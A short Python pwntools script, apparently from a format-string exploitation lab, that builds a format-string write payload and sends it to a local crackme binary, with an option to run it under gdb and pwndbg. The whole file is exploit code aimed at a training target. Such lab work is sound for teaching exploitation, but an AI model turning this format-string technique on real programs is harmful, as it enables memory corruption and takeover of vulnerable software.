#!/usr/bin/env python3

from pwn import *

context.arch = "x86"
context.bits = 32
TARGET = "/home/lab05/tut05-fmtstr/crackme0x00"
payload = fmtstr_payload(4, {0xaaaaaaaa: 0xc0ffee}, 10)
args = [TARGET]
gdbscript = '''
b *main
init-pwndbg
'''
import sys
if '-d' in sys.argv: 
    p = gdb.debug(args, gdbscript=gdbscript, env={})
else: 
    p = process(args, env={})

p.sendline(payload)
p.interactive()
